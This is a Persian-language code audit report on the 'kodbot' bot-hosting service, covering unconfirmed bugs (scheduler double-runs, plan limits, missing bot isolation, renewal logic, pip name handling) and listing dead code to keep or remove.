- **توضیح:** datetime.now() بدون منطقه‌ی زمانی است؛ در Railway معمولاً UTC یعنی ۱۲:۳۰ تهران. اگر سرویس در دقیقه‌ی 09:00 پس از اجرا ری‌استارت شود، برندگان دوباره امتیاز و کد تخفیف می‌گیرند.
- **چرا تأیید نشده:** منطقه‌ی زمانی مورد انتظار محصول و TZ سرور معلوم نیست؛ ری‌استارت در همان دقیقه نادر است.
- **روش بررسی:** بررسی TZ محیط Railway و نظر صاحب محصول؛ ثبت last_run در admin_settings طبق G7-14.

### S-30 — سقف پلن فقط ربات‌های running را می‌شمارد؛ تعداد ربات‌های متوقف/در انتظار نامحدود است
- **فایل/محل:** `kodbot/access/plans.py` — check_plan_limit (L21-L28) | **بخش:** G7
- **توضیح:** کاربر free می‌تواند بی‌نهایت استقرار در وضعیت stopped/pending/error داشته باشد (هر کدام تا MAX_UNZIPPED_MB دیسک) و هر بار درخواست تأیید برای مدیر بسازد.
- **چرا تأیید نشده:** معنای max_bots در محصول (کل یا هم‌زمان) مشخص نیست؛ شاید عمدی باشد.
- **روش بررسی:** از صاحب محصول بپرسید؛ تعداد رکوردهای غیر running یک کاربر را در DB واقعی بررسی کنید.

### S-31 — DATA_DIR در محیط ربات‌های کاربر و نوشتن مستقیم در MEDIA_DIR
- **فایل/محل:** `kodbot/config/paths.py` — MEDIA_DIR (L67)؛ services/hosting/env_vars.build_bot_env | **بخش:** G7
- **توضیح:** ربات‌های کاربر بدون ایزوله با همان کاربر سیستم اجرا می‌شوند و DATA_DIR را در env دارند؛ می‌توانند هر فایلی (از جمله کپی kodbot.db) را با نام دلخواه در MEDIA_DIR بگذارند و از طریق URL عمومی منتشر کنند یا فایل‌های رسانه‌ی ربات‌های دیگر را حذف کنند.
- **چرا تأیید نشده:** این زیرمجموعه‌ی باگ شناخته‌شده‌ی «عدم ایزوله‌سازی» (REFACTORING_REPORT §12.5) است و مالک آن بخش hosting است؛ اثر افزوده‌ی media server جداگانه بررسی نشده.
- **روش بررسی:** بررسی build_bot_env و process.start_bot_process توسط بخش hosting.

### S-32 — تمدید اشتراک، روزهای باقی‌مانده را حذف می‌کند
- **فایل/محل:** `kodbot/services/payments.py` — _activate_subscription (L48) | **بخش:** G8
- **توضیح:** expires_at همیشه از now محاسبه می‌شود؛ تمدید زودهنگام همان پلن روزهای باقی‌مانده را از بین می‌برد و خرید پلن پایین‌تر فوراً پلن بالاتر را جایگزین می‌کند.
- **چرا تأیید نشده:** ممکن است قانون عمدی کسب‌وکار باشد؛ مستندی درباره‌ی سیاست تمدید نیست.
- **روش بررسی:** از صاحب محصول سیاست تمدید را بپرسید؛ در صورت لزوم max(now, plan_expires_at فعلی برای همان پلن) + days.

### S-33 — نام کتابخانه با پسوند فایل ممکن است به‌عنوان مسیر محلی نصب شود
- **فایل/محل:** `kodbot/handlers/libraries.py` — handle_install_lib_name regex (L68) | **بخش:** G8
- **توضیح:** regex نقطه را مجاز می‌داند؛ نام‌هایی مثل 'x.whl' یا 'pkg.zip' ممکن است توسط pip به‌عنوان فایل نسبی در cwd کدبات تفسیر شوند.
- **چرا تأیید نشده:** نیاز به وجود فایل منطبق در cwd و رفتار نسخه‌ی pip دارد؛ در sandbox قابل اجرا نیست.
- **روش بررسی:** در محیط آزمایشی با pip هم‌نسخه‌ی Railway، 'pip install foo.whl' را با فایل موجود در cwd امتحان کنید؛ در صورت تایید پسوندهای .whl/.zip/.tar.gz را رد کنید.

### S-34 — شکست ارسال پیام‌های حاوی نام کاربر به‌دلیل Markdown نامعتبر در Bale
- **فایل/محل:** `kodbot/services/lottery.py` — draw_lottery (L50-L58), reports (L71-L73, L119) | **بخش:** G8
- **توضیح:** نام‌های دارای * یا _ ممکن است parse Markdown را در Bale بشکنند و پیام ارسال نشود.
- **چرا تأیید نشده:** رفتار دقیق Bale در برابر Markdown نامعتبر مستند/آزموده نشد.
- **روش بررسی:** در ربات آزمایشی Bale پیامی با '*abc' و parse_mode=Markdown بفرستید و پاسخ را ببینید.

### S-35 — اجرای دوباره‌ی جوایز هفتگی با ری‌استارت در دقیقه‌ی ۹:۰۰ شنبه
- **فایل/محل:** `kodbot/services/reports.py` — announce_weekly_winners (L93-L122) via tasks/weekly.py L15-L18 | **بخش:** G8
- **توضیح:** هیچ ثبت اجرای قبلی نیست؛ ری‌استارت در همان دقیقه امتیاز و کد تخفیف را دوباره می‌دهد.
- **چرا تأیید نشده:** پنجره‌ی زمانی یک دقیقه‌ای و وابسته به زمان دیپلوی است.
- **روش بررسی:** با ماک datetime.now در harness دو نمونه‌ی weekly_scheduler را پشت سر هم در دقیقه‌ی هدف اجرا کنید.

### کدهای بلااستفادهی مشکوک (برای جلوگیری از حذف اشتباه نگه داشته میشوند)
| نام | فایل | دلیل نگهداری |
|---|---|---|
| `content_hash / last_send_hash در stream_logs` | `kodbot/services/hosting/logs.py` | اثر واقعی ناچیز و کامنت L170 گمراه‌کننده است؛ تصمیم همراه با بازطراحی G1-03 گرفته شود. |
| ``except DeployError: raise`` | `kodbot/services/hosting/staging.py` | بی‌اثر است ولی نیت را صریح می‌کند و اگر DeployError روزی از ValueError ارث ببرد محافظ می‌شود؛ حذف ارزش کمی دارد. |
| `handle_bot_monitor` | `kodbot/handlers/hosting/bots.py` | از UI در دسترس نیست ولی route فعال دارد و قابلیت قدیمی است؛ حذف نیازمند تصمیم محصول و تغییر routes/hosting.py (بخش دیگر) است. |
| `نوشتن admin_msg_id در pending_requests` | `kodbot/handlers/hosting/deploy.py` | ستون در schema و داده‌ی موجود است (سازگاری عقب‌رو)؛ ممکن است برای ویرایش پیام مدیران پس از تأیید مفید باشد؛ تصمیم در فاز ۲. |
| `try/except (KeyError, IndexError) برای deploy_version` | `kodbot/handlers/hosting/bots.py` | دفاعی و ارزان برای DBهای قدیمی که هنوز migrate نشده‌اند؛ حذف سود محسوسی ندارد. |
| `پذیرش state 'deploy_file' در handle_deploy_submit` | `kodbot/handlers/hosting/deploy.py` | پیام راهنمای مفیدی برای کلیک زودهنگام/callback قدیمی تولید می‌کند. |
| `upsert_user تکراری در handle_start` | `kodbot/handlers/start.py` | بی‌خطر ولی تکراری؛ تصمیم در کنار اصلاح یافته‌ی ۱۳ (تشخیص کاربر جدید) گرفته شود چون handle_start تابع عمومی است. |
| `handle_admin_library_delete` | `kodbot/handlers/admin/libraries.py` | از دید جدول مسیر غیرقابل‌دسترس است؛ تصمیم حذف با بخش مالک (admin handlers). |
| `handle_change_channel` | `kodbot/handlers/admin/settings.py` | جریان تک‌کانالی قدیمی است که با مدیریت چندکانالی جایگزین شده، اما route و state آن زنده و تحت تست parity است و callback ساختگی هنوز به آن می‌رسد. حذفش بدون تصمیم محصول و به‌روزرسانی تست‌ها ممکن نیست. |
| `handle_lottery_menu_new` | `kodbot/handlers/community/challenges.py` | پیاده‌سازی متصل‌نشده‌ی قابلیت «قرعه‌کشی با خرج امتیاز»؛ حذف یا اتصال آن به lottery_menu تصمیم صاحب محصول است (REFACTORING_REPORT هم همین را گفته). |
| `handle_web_templates` | `kodbot/handlers/web/projects.py` | فقط از پیام‌های قدیمی یا callback دستی قابل دسترسی است؛ حذف route رفتار parity را تغییر می‌دهد؛ بهتر است به منو متصل یا با تصمیم محصول حذف شود. |
| `handle_web_create_group / handle_web_share_project (+ route share_to_group)` | `kodbot/handlers/web/projects.py` | قابلیت نیمه‌کاره‌ی write-only؛ همراه G6-17. تا تصمیم محصول حفظ شود و ownership اصلاح گردد. |
| `handle_web_scrape_request_prompt` | `kodbot/handlers/web/tools.py` | احتمالاً برای سازگاری با دکمه‌های پیام‌های قدیمی؛ هزینه‌ی نگهداری ناچیز است. |
| `except Exception: break در درج ورودی‌های قرعه‌کشی` | `kodbot/handlers/community/challenges.py` | نباید صرفاً حذف شود؛ باید با تراکنش واحد و rollback (G6-13) جایگزین شود. |
| `get_effective_plan` | `kodbot/access/plans.py` | فعلاً بی‌استفاده است ولی جای طبیعی resolver واحد پلن مؤثر برای اصلاح G7-02 است؛ حذف نشود، با اصلاح فعال شود. |
| `send_photo` | `kodbot/bale/client.py` | wrapper سه‌خطی هم‌سطح send_document؛ هزینه‌ی نگهداری ناچیز و احتمال استفاده‌ی آتی؛ تصمیم با صاحب محصول. |
| `register_media_file / secrets_token / build_media_public_url` | `kodbot/media/server.py` | قرارداد خارجی مستند است؛ تا تأیید صاحب محصول که هیچ مصرف‌کننده‌ی خارجی ندارد حفظ شود. |
| `CREATE TABLE IF NOT EXISTS admin_settings در set_setting` | `kodbot/db/settings_store.py` | DDL در هر نوشتن تکراری است ولی بی‌خطر؛ حذف فقط با اطمینان از ترتیب init_db در همه‌ی ورودی‌ها. |
| `send_broadcast در برابر _broadcast_to_all_users` | `kodbot/services/broadcast.py` | هر دو فعال‌اند؛ پیشنهاد تفویض send_broadcast به پیاده‌سازی واحد (G8-18) بدون حذف نام عمومی. |

### پیوست: فهرست اولیهی پاکسازی (اجرا در مرحلهی اصلاح)
- کامنت/Docstring بررسیشده: **621** بلوک — پیشنهاد حذف: **159**، خلاصهسازی: **70**، حفظ: **392**.
- کاندیدهای کد مرده: **37** مورد با شواهد کافی برای حذف، **19** مشکوک (حفظ)، **17** کاندید که در عمل استفاده میشوند (حفظ).

| حکم | نوع | نام | فایل | دلیل |
|---|---|---|---|---|
| حذف | variable | `force (پارامتر _terminate_bot_process)` | `kodbot/services/hosting/process.py` | پارامتر بی‌اثر که docstring خودش آن را بی‌معنا می‌داند. |
| حذف | variable | `bot_log_msgs` | `kodbot/core/runtime.py` | ساختار فقط‌نوشتنی که لیست نامحدود خطوط لاگ را زنده نگه می‌دارد (بخشی از G1-03). |
| حذف | branch | `if resource is None: return در _apply_resource_limits` | `kodbot/services/hosting/process.py` | شاخه‌ی غیرقابل‌دسترس. |
| حذف | duplicate | `تشخیص سطح خط لاگ (error/exception/traceback → ERROR، warn → WARNING)` | `kodbot/services/hosting/logs.py` | ادغام در یک helper کوچک داخلی تا رفتار دو مسیر هم‌سان بماند. |
| حذف | branch | `return انتهایی fmt_size` | `kodbot/utils/files.py` | شاخه‌ی غیرقابل‌دسترس. |
| حذف | branch | ``or info.filename.endswith("/")`` | `kodbot/services/hosting/staging.py` | شرط تکراری. |
| حذف | duplicate | `ساخت دستی فرمان pip در do_auto_install` | `kodbot/services/hosting/requirements.py` | تکرار کد؛ باید از _pip_install_cmd (و پس از رفع G2-02/G2-03 از install_bot_requirements_sync) استفاده شود. |
| حذف | variable | `reason` | `kodbot/services/hosting/requirements.py` | متغیر بلااستفاده (به `_reason` یا حذف هنگام ادغام). |
| حذف | duplicate | `شرط تکراری symlink` | `kodbot/services/hosting/databases.py` | ساختار گیج‌کننده؛ با helper مشترک G2-07 جایگزین شود. |
| حذف | branch | `پارامتر owner_only در _load_bot_for_actor` | `kodbot/handlers/hosting/common.py` | شاخه‌ی owner_only همیشه False است؛ حذف پارامتر رفتار را تغییر نمی‌دهد. |
| حذف | duplicate | `عبارت سه‌تایی بی‌اثر files if op == 'replace' else files` | `kodbot/handlers/hosting/database.py` | کد مرده‌ی گیج‌کننده؛ جایگزینی با files. |
| حذف | variable | `pick = None` | `kodbot/handlers/hosting/database.py` | انتساب بی‌اثر. |
| حذف | branch | `شرط اضافی وجود '/' یا بک‌اسلش در bot_name` | `kodbot/handlers/hosting/deploy.py` | شرط تکراری؛ اعتبارسنجی regex جایگزین مطمئن آن است و امنیت کم نمی‌شود. |
| حذف | variable | `پارامتر kind در _show_entry_pick` | `kodbot/handlers/hosting/upload.py` | پارامتر بی‌استفاده‌ی تابع داخلی. |
| حذف | variable | `target_user_id` | `kodbot/handlers/routes/admin.py` | مقداردهی بی‌مصرف؛ همراه با کامنت stale «FIX: استفاده از user_id که در state ذخیره شده» (L411) گمراه‌کننده است. |
| حذف | branch | `شرط زائد dtype in ('special','hourly','occasion')` | `kodbot/handlers/routes/admin.py` | بخش dtype in (...) همیشه درست است؛ فقط text.isdigit() معنا دارد. |
| حذف | function | `handle_admin_library_delete` | `kodbot/handlers/admin/libraries.py` | هیچ فراخواننده‌ای ندارد و رفتارش خطرناک است: pip uninstall سراسری روی مفسر مشترک کدبات انجام می‌دهد (کتابخانه‌ها با pip سراسری نصب می‌شوند)، پس اگر فعال شود ربات‌های دیگران و خود کدبات را می‌شکند. نسخه‌ی زنده (handle_admin_delete_library) جایگزین آن است. |
| حذف | import | `sys, subprocess` | `kodbot/handlers/admin/libraries.py` | همراه با حذف handle_admin_library_delete بلااستفاده می‌شوند. |
| حذف | duplicate | `ساخت متن و دکمه‌های جزئیات کاربر` | `kodbot/handlers/admin/users.py` | تکرار کد باید در یک تابع کمکی مشترک (مثلاً _render_user_admin_card(u) → (text, buttons)) ادغام شود. هر دو هندلر حفظ می‌شوند و فقط بلوک تکراری حذف می‌شود، تا ناسازگاری فعلی (نبود دکمه‌ی مدیر در جستجو) هم تکرار نشود. |
| حذف | duplicate | `پارس ADMIN_IDS از env با پیش‌فرض هاردکد` | `kodbot/handlers/admin/managers.py` | با اصلاح G5-01 باید از یک منبع واحد (settings.BASE_ADMIN_IDS) خوانده شود. بعد از آن `import os` هم بلااستفاده می‌شود. |
| حذف | duplicate | `dur_fa` | `kodbot/handlers/admin/settings.py` | باید یک ثابت مشترک شود تا اصلاح برچسب yearly فقط یک بار انجام شود. |
| حذف | branch | ``if max_v else 0` در svg_bar_chart` | `kodbot/handlers/admin/stats.py` | شرط غیرقابل‌دسترس است. `bar_h = (v / max_v) * (h - 2 * pad)` کافی است. |
| حذف | function | `_bot_store_rows` | `kodbot/handlers/community/bot_store.py` | تابع کمکی بلااستفاده و نادرست (فیلتر status را نادیده می‌گیرد)؛ handle_bot_store_selected کوئری خودش را دارد. |
| حذف | variable | `متغیرهای محلی بلااستفاده user_id/msg_id` | `kodbot/handlers/community/challenges.py` | کد مرده‌ی بی‌اثر؛ حذف بدون تغییر رفتار. |
| حذف | duplicate | `dur_fa (نگاشت نام فارسی مدت‌ها)` | `kodbot/handlers/commerce/subscription.py` | تجمیع در یک ثابت مشترک همراه اصلاح کلید yearly (G6-15)؛ کپی‌ها حذف شوند. |
| حذف | constant | `MAIN_MENU_TEXT` | `kodbot/ui/menus.py` | ثابت متنی بدون هیچ ارجاع؛ هندلرها متن منو را مستقیم می‌سازند. |
| حذف | constant | `LIBS_DIR (و LIBS_DIR.mkdir)` | `kodbot/config/paths.py` | ثابت و ساخت پوشه‌ی بی‌مصرف؛ حذف خط کد هیچ داده‌ای را روی Volume پاک نمی‌کند (پوشه‌ی موجود دست نمی‌خورد). |
| حذف | branch | `migration بی‌اثر extra_admin_ids` | `kodbot/db/schema.py` | شاخه‌ی مرده (if ... : pass) همراه کامنت گمراه‌کننده. |
| حذف | duplicate | `migration تکراری approved_sites.verified` | `kodbot/db/schema.py` | کد تکراری بدون اثر اضافه. |
| حذف | duplicate | `UPDATE تکراری channel_joined در check_activation` | `kodbot/access/membership.py` | نوشتن تکراری دیتابیس؛ در اصلاح G7-09 با فعال‌سازی جایگزین شود. |
| حذف | variable | `jm = 1 if j_d_n < 186 else 7` | `kodbot/utils/jalali.py` | انتساب مرده؛ همراه بازنویسی الگوریتم در G7-16 حذف می‌شود. |
| حذف | function | `_send_media_broadcast` | `kodbot/services/broadcast.py` | تابع بدون فراخوان و تکراری؛ REFACTORING_REPORT §12 هم آن را بدون فراخوانی گزارش کرده است. |
| حذف | function | `_admin_reply_and_lock` | `kodbot/services/request_locks.py` | بدون فراخوان؛ تنها مصرف‌کننده‌ی قفل (bot_store) مستقیماً _mark_locked را صدا می‌زند. |
| حذف | duplicate | `_ensure_request_lock_table (و فراخوانی آن در _mark_locked)` | `kodbot/services/request_locks.py` | DDL تکراری که در هر قفل یک اتصال و commit اضافه می‌سازد. |
| حذف | function | `generate_colored_terminal_pdf` | `kodbot/services/reports.py` | کد مرده و خراب؛ هیچ قابلیت فعالی از آن استفاده نمی‌کند. پس از حذف، importهای re، subprocess، send_document، LOGS_DIR و log در reports.py نیز بی‌استفاده می‌شوند و باید حذف شوند. |
| حذف | branch | `get_user/upsert_user داخل _send_one` | `kodbot/services/broadcast.py` | شاخه‌ی عملاً غیرقابل‌دسترس و هزینه‌بر (بخشی از G8-13). |
| حذف | import | `io` | `tests/test_services.py` | import بی‌استفاده. |